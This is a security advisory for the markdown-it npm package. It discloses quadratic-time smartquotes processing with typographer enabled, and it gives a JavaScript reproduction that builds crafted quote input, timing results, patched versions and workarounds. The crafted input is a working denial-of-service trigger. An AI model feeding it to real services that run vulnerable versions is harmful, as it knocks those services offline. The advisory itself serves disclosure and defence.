---
id: "ghsa-r7fv-28h4-cvq7"
title: "GHSA-r7fv-28h4-cvq7: markdown-it: Quadratic complexity in smartquotes with unmatched closing quotes"
aliases:
  - "GHSA-r7fv-28h4-cvq7"
  - "CVE-2026-111759"
order: 79738979
ghsa:
  id: "GHSA-r7fv-28h4-cvq7"
  severity: "HIGH"
  published: "2026-10-20T14:34:50Z"
  modified: "2026-10-20T14:34:51Z"
  ecosystems:
    - "npm"
  packages:
    - "markdown-it"
  cwes:
    - "CWE-400"
    - "CWE-407"
---

# GHSA-r7fv-28h4-cvq7: markdown-it: Quadratic complexity in smartquotes with unmatched closing quotes

| Field | Value |
| --- | --- |
| Advisory | GHSA-r7fv-28h4-cvq7 |
| Aliases | CVE-2026-111759 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html), [CWE-407](https://cwe.mitre.org/data/definitions/407.html) |
| Published | 2026-10-20T14:34:50Z |
| Modified | 2026-10-20T14:34:51Z |
| Reviewed by GitHub | 2026-10-20T14:34:50Z |
| Published by NVD | 2026-10-19T18:17:00Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | markdown-it | introduced 15.0.0, fixed 15.0.2 |  |
| npm | markdown-it | introduced 0, fixed 14.3.2 |  |

## Details

##### Impact

When `typographer: true` is enabled, specially crafted Markdown can cause quadratic processing time in the smartquotes rule, potentially leading to denial of service in applications processing untrusted input.

Many opening double quotes followed by unmatched closing single quotes cause repeated scans of the entire opener stack. The same issue occurs with the quote types reversed.

The default configuration (`typographer: false`) is not affected, but this option is enabled with high probability.

##### Reproduction

```js
import MarkdownIt from 'markdown-it'
import { performance } from 'node:perf_hooks'

const md = new MarkdownIt({ typographer: true })

for (const k of [2000, 4000, 8000, 16000, 32000]) {
  const input = '"a '.repeat(k) + "b' ".repeat(k)
  const start = performance.now()
  md.render(input)
  console.log(input.length, (performance.now() - start).toFixed(1), 'ms')
}
```

Result:

| input size | time |
| --- | --- |
| 12000 | 18ms |
| 24000 | 47ms |
| 48000 | 115ms |
| 96000 | 428ms |
| 192000 | 1586ms |

##### Patches

Fixed in **15.0.2** and **14.3.2**.

##### Workarounds

Disable typography with `typographer: false`, or disable only the smartquotes rule:

```js
md.disable('smartquotes')
```

## References

- WEB: <https://github.com/markdown-it/markdown-it/security/advisories/GHSA-r7fv-28h4-cvq7>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-111759>
- WEB: <https://github.com/markdown-it/markdown-it/commit/1b379c1b6d0522421bd1a51b77337c79af2c8670>
- WEB: <https://github.com/markdown-it/markdown-it/commit/cf27366035edf9196667110c47d9d67b030a4152>
- WEB: <https://github.com/markdown-it/markdown-it/commit/daf5a3c32303e5d9de01b12eeb725fb5990b8162>
- PACKAGE: <https://github.com/markdown-it/markdown-it>
- WEB: <https://github.com/markdown-it/markdown-it/releases/tag/14.3.2>
- WEB: <https://github.com/markdown-it/markdown-it/releases/tag/15.0.2>
